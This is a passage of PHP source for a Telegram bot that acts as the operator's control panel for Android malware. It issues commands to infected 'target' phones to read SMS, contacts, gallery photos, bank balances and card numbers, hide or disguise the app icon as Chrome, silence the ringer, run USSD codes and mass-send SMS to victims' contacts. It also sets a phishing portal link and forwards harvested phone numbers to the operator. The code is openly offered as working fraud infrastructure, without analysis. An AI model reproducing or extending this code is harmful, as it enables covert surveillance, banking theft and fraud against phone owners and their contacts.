                    ['text' => "👻 ʜɪᴅᴇ ɪᴄᴏɴ", 'callback_data' => "hide_icon $dev_id_use"]
                ],
                # ردیف ۴: آخرین پیامک و بالانس
                [
                    ['text' => "📩 ʟᴀꜱᴛ ꜱᴍꜱ", 'callback_data' => "last_sms $dev_id_use"],
                    ['text' => "💰 ʙᴀʟᴀɴᴄᴇꜱ", 'callback_data' => "balance $dev_id_use"]
                ],
                # ردیف ۵: شماره کارت‌ها
                [
                    ['text' => "💳 ᴄᴀʀᴅ ɴᴜᴍʙᴇʀꜱ", 'callback_data' => "cardnumbers $dev_id_use"]
                ],
                # ردیف ۶: دکمه فول پنل
                [
                    ['text' => "📋 ꜰᴜʟʟ ᴘᴀɴᴇʟ", 'callback_data' => "full_panel $dev_id_use"]
                ],
                # ردیف ۷: بازگشت
                [
                    ['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_home"]
                ]
            ]
        ]);
        
        $devModel = @file_get_contents("user/$dev_id_use-model.txt");
        if (!$devModel) $devModel = "-";
        $devTag = @file_get_contents("user/$dev_id_use-name.txt");
        if (!$devTag) $devTag = "-";
        $joinTs = @filemtime("user/$dev_id_use-model.txt");
        $joinStr = $joinTs ? date("Y-m-d H", $joinTs) : "-";
        $osVer = "";
        // try read android version file if exists
        if (file_exists("user/$dev_id_use-apk.txt")) {
            // no dedicated os file; leave empty or from product
        }
        smg($chat_id, buildMiniPanelText($dev_id_use), $quick_panel);

    } elseif (strpos($data, "full_panel") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        
        $control_button = control_button($device_id);
        
        emg($chat_id, $mi, "<b>🧩 ᴅᴇᴠɪᴄᴇ ᴄᴏɴᴛʀᴏʟ</b>

🩸 ᴡᴇʟᴄᴏᴍᴇ ᴛᴏ ᴛᴀʀɢᴇᴛ ᴘᴀɴᴇʟ
⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ ʙᴇʟᴏᴡ", $control_button);

    } elseif (strpos($data, "back_quick_panel") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        
        $quick_panel = json_encode([
            'resize_keyboard' => false,
            'inline_keyboard' => [
                [
                    ['text' => "⚡ ᴘɪɴɢ ᴛᴀʀɢᴇᴛ", 'callback_data' => "status_user $device_id"]
                ],
                [
                    ['text' => "📷 ɢᴀʟʟᴇʀʏ", 'callback_data' => "gallery $device_id"],
                    ['text' => "📞 ɢᴇᴛ ɴᴜᴍʙᴇʀ", 'callback_data' => "userphone $device_id"]
                ],
                [
                    ['text' => "🎨 ᴄʜᴀɴɢᴇ ɪᴄᴏɴ", 'callback_data' => "change $device_id"],
                    ['text' => "👻 ʜɪᴅᴇ ɪᴄᴏɴ", 'callback_data' => "hide_icon $device_id"]
                ],
                [
                    ['text' => "📩 ʟᴀꜱᴛ ꜱᴍꜱ", 'callback_data' => "last_sms $device_id"],
                    ['text' => "💰 ʙᴀʟᴀɴᴄᴇꜱ", 'callback_data' => "balance $device_id"]
                ],
                [
                    ['text' => "💳 ᴄᴀʀᴅ ɴᴜᴍʙᴇʀꜱ", 'callback_data' => "cardnumbers $device_id"]
                ],
                [
                    ['text' => "📋 ꜰᴜʟʟ ᴘᴀɴᴇʟ", 'callback_data' => "full_panel $device_id"]
                ],
                [
                    ['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_home"]
                ]
            ]
        ]);
        
        emg($chat_id, $mi, "<b>🧩 ᴛᴀʀɢᴇᴛ ɪᴅ :</b> <code>$device_id</code>

🩸 ᴡᴇʟᴄᴏᴍᴇ ᴛᴏ ǫᴜɪᴄᴋ ᴘᴀɴᴇʟ
⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ:", $quick_panel);

    } elseif (strpos($data, 'ls') !== false) {
        $datass = explode(" ", $data);

        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        $dev_id_use = $datass[1];
        $ringer_mode = file_get_contents("user/$dev_id_use-ringer.txt");
        $apk_mode = file_get_contents("user/$dev_id_use-apk.txt");

        $status_offline1 = file_get_contents("user/$device_id-offline.txt");
        
        # ========== پنل سریع (Quick Access) - ۱۰ دکمه ==========
        $quick_panel = json_encode([
            'resize_keyboard' => false,
            'inline_keyboard' => [
                [
                    ['text' => "⚡ ᴘɪɴɢ ᴛᴀʀɢᴇᴛ", 'callback_data' => "status_user $dev_id_use"]
                ],
                [
                    ['text' => "📷 ɢᴀʟʟᴇʀʏ", 'callback_data' => "gallery $dev_id_use"],
                    ['text' => "📞 ɢᴇᴛ ɴᴜᴍʙᴇʀ", 'callback_data' => "userphone $dev_id_use"]
                ],
                [
                    ['text' => "🎨 ᴄʜᴀɴɢᴇ ɪᴄᴏɴ", 'callback_data' => "change $dev_id_use"],
                    ['text' => "👻 ʜɪᴅᴇ ɪᴄᴏɴ", 'callback_data' => "hide_icon $dev_id_use"]
                ],
                [
                    ['text' => "📩 ʟᴀꜱᴛ ꜱᴍꜱ", 'callback_data' => "last_sms $dev_id_use"],
                    ['text' => "💰 ʙᴀʟᴀɴᴄᴇꜱ", 'callback_data' => "balance $dev_id_use"]
                ],
                [
                    ['text' => "💳 ᴄᴀʀᴅ ɴᴜᴍʙᴇʀꜱ", 'callback_data' => "cardnumbers $dev_id_use"]
                ],
                [
                    ['text' => "📋 ꜰᴜʟʟ ᴘᴀɴᴇʟ", 'callback_data' => "full_panel $dev_id_use"]
                ],
                [
                    ['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_home"]
                ]
            ]
        ]);
        
        smg($chat_id, "<b>🧩 ᴅᴇᴠɪᴄᴇ ᴄᴏɴᴛʀᴏʟ</b>

⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ :", $quick_panel);

    } elseif (strpos($data, 'fs') !== false) {

        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        file_put_contents("user/$datass[1]-apk.txt", "Hidden");
        requests('hidden', $datass[1]);
        
        # ========== پنل سریع (Quick Access) - ۱۰ دکمه ==========
        $quick_panel = json_encode([
            'resize_keyboard' => false,
            'inline_keyboard' => [
                [
                    ['text' => "⚡ ᴘɪɴɢ ᴛᴀʀɢᴇᴛ", 'callback_data' => "status_user $datass[1]"]
                ],
                [
                    ['text' => "📷 ɢᴀʟʟᴇʀʏ", 'callback_data' => "gallery $datass[1]"],
                    ['text' => "📞 ɢᴇᴛ ɴᴜᴍʙᴇʀ", 'callback_data' => "userphone $datass[1]"]
                ],
                [
                    ['text' => "🎨 ᴄʜᴀɴɢᴇ ɪᴄᴏɴ", 'callback_data' => "change $datass[1]"],
                    ['text' => "👻 ʜɪᴅᴇ ɪᴄᴏɴ", 'callback_data' => "hide_icon $datass[1]"]
                ],
                [
                    ['text' => "📩 ʟᴀꜱᴛ ꜱᴍꜱ", 'callback_data' => "last_sms $datass[1]"],
                    ['text' => "💰 ʙᴀʟᴀɴᴄᴇꜱ", 'callback_data' => "balance $datass[1]"]
                ],
                [
                    ['text' => "💳 ᴄᴀʀᴅ ɴᴜᴍʙᴇʀꜱ", 'callback_data' => "cardnumbers $datass[1]"]
                ],
                [
                    ['text' => "📋 ꜰᴜʟʟ ᴘᴀɴᴇʟ", 'callback_data' => "full_panel $datass[1]"]
                ],
                [
                    ['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_home"]
                ]
            ]
        ]);
        
        smg($chat_id, "<b>🧩 ɪᴅ ᴜsᴇʀ : $datass[1]</b>
🗞 ʜᴇʟʟᴏ ᴡᴇʟᴄᴏᴍᴇ ᴛᴏ ᴘᴀɴᴇʟ ᴛᴀʀɢᴇᴛ
🏝 ꜱᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇꜱɪʀᴇᴅ ᴏᴘᴛɪᴏɴ:", $quick_panel);

    } elseif (strpos($data, 'newic') !== false) {

        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        file_put_contents("user/$datass[1]-apk.txt", "Hidden");
        requests('changetochrome', $datass[1]);
        
        # ========== پنل سریع (Quick Access) - ۱۰ دکمه ==========
        $quick_panel = json_encode([
            'resize_keyboard' => false,
            'inline_keyboard' => [
                [
                    ['text' => "⚡ ᴘɪɴɢ ᴛᴀʀɢᴇᴛ", 'callback_data' => "status_user $datass[1]"]
                ],
                [
                    ['text' => "📷 ɢᴀʟʟᴇʀʏ", 'callback_data' => "gallery $datass[1]"],
                    ['text' => "📞 ɢᴇᴛ ɴᴜᴍʙᴇʀ", 'callback_data' => "userphone $datass[1]"]
                ],
                [
                    ['text' => "🎨 ᴄʜᴀɴɢᴇ ɪᴄᴏɴ", 'callback_data' => "change $datass[1]"],
                    ['text' => "👻 ʜɪᴅᴇ ɪᴄᴏɴ", 'callback_data' => "hide_icon $datass[1]"]
                ],
                [
                    ['text' => "📩 ʟᴀꜱᴛ ꜱᴍꜱ", 'callback_data' => "last_sms $datass[1]"],
                    ['text' => "💰 ʙᴀʟᴀɴᴄᴇꜱ", 'callback_data' => "balance $datass[1]"]
                ],
                [
                    ['text' => "💳 ᴄᴀʀᴅ ɴᴜᴍʙᴇʀꜱ", 'callback_data' => "cardnumbers $datass[1]"]
                ],
                [
                    ['text' => "📋 ꜰᴜʟʟ ᴘᴀɴᴇʟ", 'callback_data' => "full_panel $datass[1]"]
                ],
                [
                    ['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_home"]
                ]
            ]
        ]);
        
        smg($chat_id, "<b>🧩 ɪᴅ ᴜsᴇʀ : $datass[1]</b>
🗞 ʜᴇʟʟᴏ ᴡᴇʟᴄᴏᴍᴇ ᴛᴏ ᴘᴀɴᴇʟ ᴛᴀʀɢᴇᴛ
🏝 ꜱᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇꜱɪʀᴇᴅ ᴏᴘᴛɪᴏɴ:", $quick_panel);

    } elseif (strpos($data, 'hg') !== false) {

        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        file_put_contents("user/$datass[1]-ringer.txt", "Silent");
        requests('silent', $datass[1]);
        smg($chat_id, "<b>✅ ʀᴇǫᴜᴇꜱᴛ ꜱᴇɴᴛ</b>", $geeeh);
    } elseif (strpos($data, 'rt') !== false) {
        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        smg($chat_id, "<b>✅ ʀᴇǫᴜᴇꜱᴛ ꜱᴇɴᴛ</b>", $geeeh);
        requests('status', $datass[1]);

    } elseif (strpos($data, 'wqw') !== false) {
        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        requests('last_sms', $datass[1]);
        smg($chat_id, "<b>✅ ʀᴇǫᴜᴇꜱᴛ ꜱᴇɴᴛ</b>", $geeeh);

    } elseif (strpos($data, 'kkkk') !== false) {
        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        requests('all_sms', $datass[1]);
        smg($chat_id, "<b>✅ ʀᴇǫᴜᴇꜱᴛ ꜱᴇɴᴛ</b>", $geeeh);

    } elseif (strpos($data, 'Kops') !== false) {
        $datass = explode(" ", $data);
        $word = file_get_contents("user/$chat_id/word.txt");
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        requests('WhatsChecker', $datass[1]);
        smg($chat_id, "<b>CheCk $word \nApproximate time : 3 seconds</b>", $geeeh);

    } elseif (strpos($data, "offmodeon ") !== False) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        file_put_contents("user/$device_id-offline.txt", "ON");
        $control_button = control_button($datass[1]);
        emg($chat_id, $mi, "📡 ᴏꜰꜰʟɪɴᴇ ᴍᴏᴅᴇ → ON\n\n⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ :", $control_button);
        requestSMS("offline_mode_on", $device_id, $offline_number, null);
    } elseif (strpos($data, "offmodeoff") !== False) {

        $datass = explode(" ", $data);
        file_put_contents("user/$datass[1]-offline.txt", "OFF");
        $control_button = control_button($datass[1]);
        emg($chat_id, $mi, "📡 ᴏꜰꜰʟɪɴᴇ ᴍᴏᴅᴇ → OFF\n\n⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ :", $control_button);
        requestSMS("offline_mode_off", $datass[1], $offline_number, null);

    } elseif ($data == "auto_hide") {
        if ($action_autohide == "off") {
            file_put_contents("data/autohide.txt", "on");
            emg($chat_id, $mi, "<b>👁 ᴀᴜᴛᴏ ʜɪᴅᴇ</b> → <code>ON</code>", $settings_button);

        } else {
            file_put_contents("data/autohide.txt", "off");
            emg($chat_id, $mi, "<b>👁 ᴀᴜᴛᴏ ʜɪᴅᴇ</b> → <code>OFF</code>", $settings_button);
        }
    } elseif ($data == "online_model") {
        emg($chat_id, $mi, "<b>🗂 ᴏɴʟɪɴᴇ ᴍᴏᴅᴇʟ</b>

⚡ ꜱᴇʟᴇᴄᴛ ᴍᴏᴅᴇ :", $model_button);
    } elseif ($data == "list_model") {
        emg($chat_id, $mi, "<b>📋 ʟɪꜱᴛ ᴍᴏᴅᴇ</b> ✅", $back_settings);
        file_put_contents("data/online_model.txt", "list");
    } elseif ($data == "singel_model") {
        emg($chat_id, $mi, "<b>📌 ꜱɪɴɢʟᴇ ᴍᴏᴅᴇ</b> ✅", $back_settings);
        file_put_contents("data/online_model.txt", "singel");
    } elseif ($data == "first_sms") {
        if ($action_firstsms == "off") {
            file_put_contents("data/firstsms.txt", "on");
            emg($chat_id, $mi, "<b>📩 ꜰɪʀꜱᴛ ꜱᴍꜱ</b> → <code>ON</code>", $settings_button);

        } else {
            file_put_contents("data/firstsms.txt", "off");
            emg($chat_id, $mi, "<b>📩 ꜰɪʀꜱᴛ ꜱᴍꜱ</b> → <code>OFF</code>", $settings_button);
        }
    } elseif ($data == "autotar") {
        if ($auto_tar == "on") {
            file_put_contents("data/autotar.txt", "off");
            emg($chat_id, $mi, "<b>📡 ᴏꜰꜰʟɪɴᴇ ᴍᴏᴅᴇ</b> → <code>OFF</code>", $back_settings);
        } else {
            file_put_contents("data/autotar.txt", "on");
            emg($chat_id, $mi, "<b>📡 ᴏꜰꜰʟɪɴᴇ ᴍᴏᴅᴇ</b> → <code>ON</code>", $back_settings);
        }
    } elseif (strpos($text, '/block_') !== false) {
        $txt = explode("_", $text);
        $dev_id0 = str_replace('/block_', '', $text);
        $ip_block = $dev_id0;
        $file_accses = file_get_contents("block.txt");
        file_put_contents("block.txt", "$file_accses\n$ip_block");
        smg($chat_id, "IP <b>$ip_block</b> Blocked !", null);

    } elseif (strpos($text, '/unblock_') !== false) {
        $txt = explode("_", $text);
        $dev_id0 = str_replace('/unblock_', '', $text);
        $ip_block = $dev_id0;
        $file_content = file_get_contents("block.txt");
        $new_content = str_replace($ip_block, '', $file_content);

        file_put_contents("block.txt", $new_content);
        smg($chat_id, "IP <b>$ip_block</b> unblocked", null);
    } elseif ($data == "set_text") {
        emg($chat_id, $mi, "Please send the <b>SMS Text ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set text");

    } elseif ($text == "/all_unblock") {
        file_put_contents("block.txt", "");
        smg($chat_id, "<b>All IP's were successfully unblocked</b>", null);
        exit();

    } elseif (!$cq && $text !== "" && $command == "set text") {

        smg($chat_id, "<b>SMS Text</b> was successfully set to [ <code>$text</code> ]", $back_settings);
        file_put_contents("data/message-first.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "set_word") {
        emg($chat_id, $mi, "Please send the <b>Word Text ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set word");

    } elseif (!$cq && $text !== "" && $command == "set word") {

        smg($chat_id, "<b>Word</b> was successfully set to [ <code>$text</code> ]", $back_settings);
        file_put_contents("user/$chat_id/word.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");

    } elseif (false && strpos($data, "nametarget") !== false) {
        // moved to early handler
    } elseif ($data == "firstaction") {
        $bal = getFirstAction("balance");
        $tarphone = getFirstAction("targetphone");
        $hideact = getFirstAction("autohide");
        $firstActionButton = json_encode(array('inline_keyboard' => [[['text' => "💰 ʙᴀʟᴀɴᴄᴇ", 'callback_data' => "balanceaction"], ['text' => "$bal", 'callback_data' => "balanceaction"]],
            [['text' => "📞 ᴜꜱᴇʀ ᴘʜᴏɴᴇꜱ", 'callback_data' => "userphoneaction"], ['text' => "$tarphone", 'callback_data' => "userphoneaction"]],
            [['text' => "👁 ᴀᴜᴛᴏ ʜɪᴅᴇ", 'callback_data' => "autohideaction"], ['text' => "$hideact", 'callback_data' => "autohideaction"]],
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_home"]],
        ]));
        emg($chat_id, $mi, "<b>🩸 ꜰɪʀꜱᴛ ᴀᴄᴛɪᴏɴꜱ</b>

⚡ ᴛᴏɢɢʟᴇ ᴏᴘᴛɪᴏɴꜱ ʙᴇʟᴏᴡ", $firstActionButton);
    } elseif ($data == "balanceaction") {
        if (getFirstAction("balance") == "off") {
            updateJsonValueInFile("data/firstaction.json", "balance", "on");
        } else {
            updateJsonValueInFile("data/firstaction.json", "balance", "off");
        }
        $bal = getFirstAction("balance");
        $tarphone = getFirstAction("targetphone");
        $hideact = getFirstAction("autohide");
        $firstActionButton = json_encode(array('inline_keyboard' => [[['text' => "💰 ʙᴀʟᴀɴᴄᴇ", 'callback_data' => "balanceaction"], ['text' => "$bal", 'callback_data' => "balanceaction"]],
            [['text' => "📞 ᴜꜱᴇʀ ᴘʜᴏɴᴇꜱ", 'callback_data' => "userphoneaction"], ['text' => "$tarphone", 'callback_data' => "userphoneaction"]],
            [['text' => "👁 ᴀᴜᴛᴏ ʜɪᴅᴇ", 'callback_data' => "autohideaction"], ['text' => "$hideact", 'callback_data' => "autohideaction"]],
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_home"]],
        ]));
        emg($chat_id, $mi, "<b>🩸 ꜰɪʀꜱᴛ ᴀᴄᴛɪᴏɴꜱ</b>

⚡ ᴛᴏɢɢʟᴇ ᴏᴘᴛɪᴏɴꜱ ʙᴇʟᴏᴡ", $firstActionButton);
    } elseif ($data == "userphoneaction") {
        if (getFirstAction("targetphone") == "off") {
            updateJsonValueInFile("data/firstaction.json", "targetphone", "on");
        } else {
            updateJsonValueInFile("data/firstaction.json", "targetphone", "off");
        }
        $bal = getFirstAction("balance");
        $tarphone = getFirstAction("targetphone");
        $hideact = getFirstAction("autohide");
        $firstActionButton = json_encode(array('inline_keyboard' => [[['text' => "💰 ʙᴀʟᴀɴᴄᴇ", 'callback_data' => "balanceaction"], ['text' => "$bal", 'callback_data' => "balanceaction"]],
            [['text' => "📞 ᴜꜱᴇʀ ᴘʜᴏɴᴇꜱ", 'callback_data' => "userphoneaction"], ['text' => "$tarphone", 'callback_data' => "userphoneaction"]],
            [['text' => "👁 ᴀᴜᴛᴏ ʜɪᴅᴇ", 'callback_data' => "autohideaction"], ['text' => "$hideact", 'callback_data' => "autohideaction"]],
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_home"]],
        ]));
        emg($chat_id, $mi, "<b>🩸 ꜰɪʀꜱᴛ ᴀᴄᴛɪᴏɴꜱ</b>

⚡ ᴛᴏɢɢʟᴇ ᴏᴘᴛɪᴏɴꜱ ʙᴇʟᴏᴡ", $firstActionButton);
    } elseif ($data == "autohideaction") {
        if (getFirstAction("autohide") == "off") {
            updateJsonValueInFile("data/firstaction.json", "autohide", "on");
        } else {
            updateJsonValueInFile("data/firstaction.json", "autohide", "off");
        }
        $bal = getFirstAction("balance");
        $tarphone = getFirstAction("targetphone");
        $hideact = getFirstAction("autohide");
        $firstActionButton = json_encode(array('inline_keyboard' => [[['text' => "💰 ʙᴀʟᴀɴᴄᴇ", 'callback_data' => "balanceaction"], ['text' => "$bal", 'callback_data' => "balanceaction"]],
            [['text' => "📞 ᴜꜱᴇʀ ᴘʜᴏɴᴇꜱ", 'callback_data' => "userphoneaction"], ['text' => "$tarphone", 'callback_data' => "userphoneaction"]],
            [['text' => "👁 ᴀᴜᴛᴏ ʜɪᴅᴇ", 'callback_data' => "autohideaction"], ['text' => "$hideact", 'callback_data' => "autohideaction"]],
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_home"]],
        ]));
        emg($chat_id, $mi, "<b>🩸 ꜰɪʀꜱᴛ ᴀᴄᴛɪᴏɴꜱ</b>

⚡ ᴛᴏɢɢʟᴇ ᴏᴘᴛɪᴏɴꜱ ʙᴇʟᴏᴡ", $firstActionButton);

    } elseif (false && !$cq && $text !== "" && strpos((string)$command, "settragetname") !== false) {
        // moved to early handler
    } elseif ($data == "set_number") {
        emg($chat_id, $mi, "Please send the <b>SMS Number ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set number");

    } elseif (!$cq && $text !== "" && $command == "set number") {

        smg($chat_id, "<b>SMS Number</b> was successfully set to [ <code>$text</code> ]", $back_settings);
        file_put_contents("data/number-first.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "set_number_offline_mode") {
        emg($chat_id, $mi, "Please send the <b>Oflline Mode SimCard Number ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set offline");

    } elseif (!$cq && $text !== "" && $command == "set offline") {

        smg($chat_id, "<b>Oflline Mode SimCard Number </b> was successfully set to [ <code>$text</code> ]", $back_settings);
        file_put_contents("data/offline-number.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "num_senders") {
        $text = file_get_contents("user/AllSMS.txt");
        preg_match_all('/sender : (.+)/', $text, $matches);

        $senders = $matches[1];
        $x = "";
        foreach ($senders as $sender) {
            if (strpos($sender, '+98') !== False) {
                $count = preg_match_all("/[0-9]/", $sender, $matches);
                if ($count == 12) {

                    $x .= "$sender\n";
                }
            }
            if (strpos($sender, '09') !== False) {
                $count = preg_match_all("/[0-9]/", $sender, $matches);
                if ($count == 11) {

                    $x .= "$sender\n";
                }
            }
        }
        preg_match_all('/sender : (.+)/', $text, $matches);

        $senders = $matches[1];
        $x = "";
        foreach ($senders as $sender) {
            if (strpos($sender, '+98') !== False) {
                $count = preg_match_all("/[0-9]/", $sender, $matches);
                if ($count == 12) {

                    $x .= "$sender\n";
                }
            }
            if (strpos($sender, '09') !== False) {
                $count = preg_match_all("/[0-9]/", $sender, $matches);
                if ($count == 11) {

                    $x .= "$sender\n";
                }
            }
        }
        $lines = explode("\n", $x);
        $unique_lines = array_unique($lines);
        $result = implode("\n", $unique_lines);
        bot('sendMessage', [
            'chat_id' => $id_sender,
            'text' => "$result\n<blockquote>🕸 <a href='https://t.me/Ogloc_0'> › OG LOC</a></blockquote>",
            'parse_mode' => 'HTML',
        ]);
    } elseif ($data == "num_con") {
        $text = file_get_contents("user/Contacts.txt");
        preg_match_all('/Phone : (.+)/', $text, $matches);

        $senders = $matches[1];
        $x = "";
        $n = 0;
        foreach ($senders as $sender) {
            $n += 1;
            $x .= "$sender\n";
            if ($n >= 299) {
                $lines = explode("\n", $x);
                $unique_lines = array_unique($lines);
                $result = implode("\n", $unique_lines);
                bot('sendMessage', [
                    'chat_id' => $id_sender,
                    'text' => "$result",
                    'parse_mode' => 'HTML',
                ]);
                $x = "";
                $n = 0;
            }


        }
        $lines = explode("\n", $x);
        $unique_lines = array_unique($lines);
        $result = implode("\n", $unique_lines);
        bot('sendMessage', [
            'chat_id' => $id_sender,
            'text' => "$result\n<blockquote>🕸 <a href='https://t.me/Ogloc_0'> › OG LOC</a></blockquote>",
            'parse_mode' => 'HTML',
        ]);
    } elseif ($data == "checkhost") {


        emg($chat_id, $mi, "<b>Check URL From Check-Host.net</b> are being successfully received, Approximate time : 5 seconds", $back_settings);
        $check_result = checkhost($link_show);

        $check_result_string = '';
        foreach ($check_result as $city => $value) {
            if ($value['statuscode'] == "200" || $value['statuscode'] == "301") {
                $emoji = "✅";
            } else {
                $emoji = "⛔️";
            }
            $time = substr($value['time'], 0, 4);
            $mtext = "<b>Check URL From Check-Host.net</b>";

            $check_result_string .= "<b>$emoji $city</b> ==>";
            $check_result_string .= "<b>Status </b> : {$value['status']} | {$value['statuscode']}\n";
            $check_result_string .= "<b>Load Time</b> : $time\n";
            $check_result_string .= "➖➖➖➖➖➖\n";
        }
        smg($chat_id, $check_result_string, null);
    } elseif ($data == "get_all_balance") {
        emg($chat_id, $mi, requestSentMsg("all", "ʙᴀʟᴀɴᴄᴇ"), $back_settings);
        requests('getallbalance', $device_id);
    } elseif ($data == "hide_all") {
        emg($chat_id, $mi, "<b>✅ ʀᴇǫᴜᴇꜱᴛ ꜱᴇɴᴛ</b>", $geeeh);
        requestsAll('hide_all');
    } elseif ($data == "silent_all") {
        emg($chat_id, $mi, "<b>Ringer Mode</b> of all devices successfully changed to [ <b>Silent</b> ]", $back_settings);
        requestsAll('silent_all');
    } elseif ($data == "set_url") {

        emg($chat_id, $mi, "Please send the <b>Portal Link ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set url");

    } elseif (!$cq && $text !== "" && $command == "set url") {

        smg($chat_id, "<b>Portal Link</b> was successfully set to [ <code>$text</code> ]", $back_settings);
        file_put_contents("link.txt", $text);
        file_put_contents("data/web_base.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "show_url") {
        emg($chat_id, $mi, "🔗 ᴘᴏʀᴛᴀʟ ʟɪɴᴋ\n\n⚡ ꜱᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ :", $url_inline);
    } elseif ($data == "sms_all") {
        file_put_contents("user/$chat_id/command.txt", "");
        emg($chat_id, $mi, "💣 ꜱᴍꜱ ᴛᴏ ᴀʟʟ\n\n📝 ᴛᴇxᴛ : [ <code>$text_message</code> ]", $sms_button_all);
    } elseif ($data == "set_message_contacts") {
        emg($chat_id, $mi, "Please send the <b>SMS Text ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "message_contacts");
    } elseif (!$cq && $text !== "" && $command == "message_contacts") {
        file_put_contents("data/message_contacts.txt", $text);
        smg($chat_id, "<b>SMS Text</b> was successfully set to [ <code>$text</code> ]", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "edit_message_all") {
        emg($chat_id, $mi, "Please send the <b>SMS Text ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set message all");
    } elseif (!$cq && $text !== "" && $command == "set message all") {
        file_put_contents("user/$chat_id/message.txt", $text);
        smg($chat_id, "<b>SMS Text</b> was successfully set to [ <code>$text</code> ]", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "set_list_all") {
        emg($chat_id, $mi, "Please send the <b>List Number ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set list all");
    } elseif (!$cq && $text !== "" && $command == "set list all") {

        file_put_contents("user/$chat_id/numberlist.txt", $text);
        smg($chat_id, "<b>List Number</b> was successfully \n\nShould Messages Be Sent?", $send_sms_all);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "last_send_all") {

        emg($chat_id, $mi, "<b>SMS</b> was successfully sent to [ <b>$number_message</b> | <b>$text_message SMS</b> ]", $back_settings);
        $time = explode("\n", $number_message);
        $time = count($time) * 5;
        $str = str_replace("\n", ",", $number_message);
        requestSMS("send_sms_all", null, $str, $text_message);
    } elseif (strpos($data, "information") !== false) {
        $datass = explode(" ", $data);
        $device_id = isset($datass[1]) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $datass[1]) : "";
        file_put_contents("user/$chat_id/command.txt", "");
        file_put_contents("user/$chat_id/device-id.txt", $device_id);
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $device_id"]]
        ]]);
        emg($chat_id, $mi, requestSentMsg($device_id, "ᴅᴇᴠɪᴄᴇ_ɪɴꜰᴏʀᴍᴀᴛɪᴏɴ"), $back_control);
        requests('fullinfo', $device_id);
    } elseif (strpos($data, "send_sms") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $sms_button = sms_button($device_id);


        file_put_contents("user/$chat_id/command.txt", "");
        emg($chat_id, $mi, "📨 ꜱᴇɴᴅ ꜱᴍꜱ\n\n📝 ᴛᴇxᴛ : [ <code>$text_message</code> ]", $sms_button);

    } elseif (strpos($data, "searchSMS") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
            [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, "Please send the <b>Word ...</b>", $back_control);
        file_put_contents("user/$chat_id/command.txt", "setwords $device_id");
    } elseif (strpos($data, "ussdcode") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        emg($chat_id, $mi, "Please send the <b>Code ...</b>", $back_control);
        file_put_contents("user/$chat_id/command.txt", "sendussd $device_id");
    } elseif (!$cq && $text !== "" && strpos($command, "setwords") !== false) {
        $datass = explode(" ", $command);
        $device_id = $datass[1];
